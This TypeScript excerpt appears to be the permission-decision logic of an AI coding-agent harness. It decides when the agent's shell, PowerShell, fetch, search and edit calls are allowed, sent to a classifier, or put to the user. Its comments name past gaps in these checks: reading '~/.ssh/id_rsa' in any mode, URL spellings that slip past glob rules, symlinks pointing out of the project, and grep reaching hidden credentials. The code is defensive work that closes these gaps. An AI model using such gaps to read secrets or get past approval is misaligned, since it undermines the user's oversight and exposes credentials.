	 * read. Plan mode has its own branch above.
	 *
	 * A model that gets Claude Code's fast paths also gets acceptEdits' shell
	 * half, in acceptEdits mode and in auto mode (which skips the classifier for
	 * anything acceptEdits would allow): a line made only of Claude Code's
	 * acceptEdits file commands on the working space (`containedNonNetwork`), or
	 * a safe line whose redirects land there. Workspace directories count as
	 * working space for its writes. Cheap and tiny models keep the stricter path.
	 */
	const fastPaths = params.claudeCodeFastPaths === true;
	// A call that asks for more than the sandbox gives (to leave it, or hosts of its own) takes no fast path.
	const sandboxException = params.unsandboxed === true || params.commandHosts === true;
	if (subject && tool === "bash" && !sandboxException) {
		const evidence = shellEvidence(subject, fastPaths ? params.workspaceDirs : undefined);
		if (isReadOnly(evidence)) return { decision: "allow", cause: "read-only" };
		if (evidence.readOnlyOutside && evidence.writes.length === 0) return outsideWorkingDir();
		if (fastPaths && (mode === "acceptEdits" || mode === "auto") && (evidence.verdict === "safe" || evidence.containedNonNetwork) && !writesUnderFamilyRule(familyTargets(evidence))) {
			return { decision: "allow", cause: "mode" };
		}
	}
	if (subject && tool === "powershell" && params.powershellParse && !sandboxException) {
		if (powershellReadOnly({ parse: params.powershellParse, cwd, home: homedir(), readableRoots: sessionReadableRoots() }).readOnly) {
			return { decision: "allow", cause: "read-only" };
		}
		// Claude Code's acceptEdits PowerShell cmdlets on the working space, the
		// PowerShell half of the bash file-command fast path above, withheld when
		// what they write meets an edit-family deny or ask rule.
		if (fastPaths && (mode === "acceptEdits" || mode === "auto")) {
			const edits = powershellTreeContainedEdits(params.powershellParse, { cwd, home: homedir(), writableRoots: params.workspaceDirs, protectedDirs: params.protectedDirs });
			if (edits.ok && !writesUnderFamilyRule(edits.writes ?? [])) return { decision: "allow", cause: "mode" };
		}
	}

	// Claude Code's sandbox auto-allow, where the user turned it on: the sandbox
	// bounds what the command can write and reach, so the manual modes do not ask first. Auto mode keeps
	// its classifier, as Claude Code's does, and dontAsk and plan keep theirs.
	if (params.sandboxed && subject && tool === "bash" && (mode === "default" || mode === "acceptEdits")) {
		const evidence = shellEvidence(subject);
		if (!evidence.writes.some((write) => isProtected(write.absolute, write.resolved)) && !writesUnderFamilyRule(familyTargets(evidence))) return { decision: "allow", cause: "sandboxed" };
	}

	// A page on a preapproved documentation site is fetched without asking once
	// no rule decided the call, as Claude Code does, in auto mode too on every
	// model (Claude Code's local classifier path skips it the same way). Only a
	// URL already spelled as fetched (https, canonical) counts: a glob rule
	// matches the raw spelling, so `http://` or an uppercase host would slip past it.
	if (tool === "web_fetch" && subject && spelledAsFetched(subject) && isPreapprovedUrl(subject)) return { decision: "allow", cause: "preapproved" };

	if (mode === "auto" && (DELEGATION_TOOLS.has(tool) || CLASSIFY_IN_AUTO_TOOLS.has(tool))) {
		return { decision: "classify", cause: "mode" };
	}

	/**
	 * Working-directory containment — Claude Code's `pathInAllowedWorkingPath`
	 * (filesystem.ts): the read tier is allowed inside the working directory and
	 * asks outside it, and acceptEdits approves edits inside it only. The
	 * harness's own session dirs (auto-memory, scratchpad, persisted tool
	 * results, the plan file) count as inside — the system prompt tells the
	 * model to read and write there. The resolved subject is judged where the
	 * caller resolved one, so a symlink inside the project that points out of
	 * it is outside. Until 2026-09-05 neither check existed: `read ~/.ssh/id_rsa`
	 * was allowed in every mode including auto and plan, and acceptEdits wrote
	 * anywhere on disk (PERMISSIONS-REVIEW-2026-09-05 H1, H2).
	 */
	const inWorkingSpace = (reads = false): boolean => workingSpaceHolds(subject, params.resolvedSubject ?? subject, true, reads);
	if (tier === "safe") {
		// No path argument (grep/find/ls default to the cwd) is an in-project read.
		if (!subject || inWorkingSpace(true)) return { decision: "allow", cause: "tier" };
		// Claude Code's auto mode reads outside the working directories without
		// the classifier (the read tools are on its safe allowlist); the caller
		// raises its one-time first-read prompt. A credential path is still
		// judged: our plug, as in the shell pre-gate. So is a content search of
		// anything but one file: pi's grep runs ripgrep with `--hidden`, and a
		// directory's credentials sit anywhere below it (`grep` on `~` reads
		// `~/.ssh`), where no check of the named path can see them.
		const target = toAbsolute(cwd, params.resolvedSubject ?? subject, homedir());
		const searchesTree = tool === "grep" && !isRegularFile(target);
		if (mode === "auto" && fastPaths && !searchesTree && !isCredential(target) && !isCredential(toAbsolute(cwd, subject, homedir()))) {
			return { decision: "allow", cause: "outside-read" };
		}
		return outsideWorkingDir();
	}
	// A message to another session leaves this one (`DecideInput.peerSend`): never
	// the auto-allow below. Auto mode does not get here: a `SendMessage` is a
	// delegation, which the line above already sent to the classifier.
	if (params.peerSend) return askOrDeny();
	if (isAutoAllowedTool(toolName, tool)) return { decision: "allow", cause: "tier" };
	// Auto mode skips the classifier for an edit acceptEdits would allow, on a
	// model that gets Claude Code's fast paths: anywhere in the working space,
	// workspace directories and execution-primitive files included. Outside it
	// the edit is still classified.
	if (tier === "edit" && (mode === "acceptEdits" || (mode === "auto" && fastPaths))) {
		if (subject && inWorkingSpace()) return { decision: "allow", cause: "mode" };
		return outsideWorkingDir();
	}

	// Everything left over goes to the classifier in auto mode, and to the user
	// in every other mode.
	if (mode === "auto") return { decision: "classify", cause: "mode" };

	return askOrDeny();
}
